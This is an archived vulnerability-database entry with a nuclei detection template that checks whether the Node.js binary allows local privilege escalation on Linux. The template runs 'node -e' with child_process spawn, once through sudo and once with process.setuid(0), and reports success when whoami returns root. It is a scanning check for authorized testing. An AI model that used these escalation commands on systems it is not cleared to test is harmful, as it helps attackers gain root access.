---
title: 'privesc-node: Node - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Node
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-node.yaml
biupoc_url: https://poc.biu.life/ti/zmBHnyzIXcOKFZEWLhYnv46FpNBiqFro99GR2pacCHW0smwBOskkpjZwu7Vwl9HcZJwqZ0css7Wx_NnTk-Y
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-node.yaml
- https://medium.com/h7w/node-js-local-privilege-escalation-vulnerability-0963cf7d44fb
- https://www.sentinelone.com/vulnerability-database/cve-2024-21892/
- https://hackerone.com/reports/1211160
- https://gtfobins.org/gtfobins/node/
- https://forum.hackthebox.com/t/node-a-4th-way-to-root-privesc-writeup-of-the-method-used/3013
- https://www.attackiq.com/2021/07/02/dsa-lpe-node-js-win/
- https://stratus-red-team.cloud/attack-techniques/kubernetes/k8s.privilege-escalation.nodes-proxy/
- https://github.com/advisories/GHSA-33p5-m25c-cp6w
---

# privesc-node: Node - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zmBHnyzIXcOKFZEWLhYnv46FpNBiqFro99GR2pacCHW0smwBOskkpjZwu7Vwl9HcZJwqZ0css7Wx_NnTk-Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Node
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Node.js is a popular open-source, cross-platform JavaScript runtime environment that executes JavaScript code outside of a web browser. It is commonly used for building scalable network applications and is known for its event-driven, non-blocking I/O model. Node.js is widely used for server-side scripting and has a large ecosystem of libraries and frameworks.

## PoC

```yaml
id: privesc-node

info:
  name: Node - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Node.js is a popular open-source, cross-platform JavaScript runtime environment that executes JavaScript code outside of a web browser. It is commonly used for building scalable network applications and is known for its event-driven, non-blocking I/O model. Node.js is widely used for server-side scripting and has a large ecosystem of libraries and frameworks.
  reference:
    - https://gtfobins.github.io/gtfobins/node/
  metadata:
    verified: true
    max-request: 4
  tags: code,linux,node,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      node -e 'require("child_process").spawn("whoami", {stdio: [0, 1, 2]})'

  - engine:
      - sh
      - bash
    source: |
      sudo node -e 'require("child_process").spawn("whoami", {stdio: [0, 1, 2]})'

  - engine:
      - sh
      - bash
    source: |
      node -e 'process.setuid(0); require("child_process").spawn("whoami", {stdio: [0, 1, 2]})'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
          - 'contains(code_4_response, "root")'
        condition: or
# digest: 4a0a00473045022100adc765ab51a966ddd477007affad54660156da94b2e4fc8f591f319ca4cec30b022077e9685f71799a5101c64ff96d50f9eaca768baf722b8a2aba38af008ac39fef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-node-node-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-node-node-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-node.yaml
- https://medium.com/h7w/node-js-local-privilege-escalation-vulnerability-0963cf7d44fb
- https://www.sentinelone.com/vulnerability-database/cve-2024-21892/
- https://hackerone.com/reports/1211160
- https://gtfobins.org/gtfobins/node/
- https://forum.hackthebox.com/t/node-a-4th-way-to-root-privesc-writeup-of-the-method-used/3013
- https://www.attackiq.com/2021/07/02/dsa-lpe-node-js-win/
- https://stratus-red-team.cloud/attack-techniques/kubernetes/k8s.privilege-escalation.nodes-proxy/
- https://github.com/advisories/GHSA-33p5-m25c-cp6w
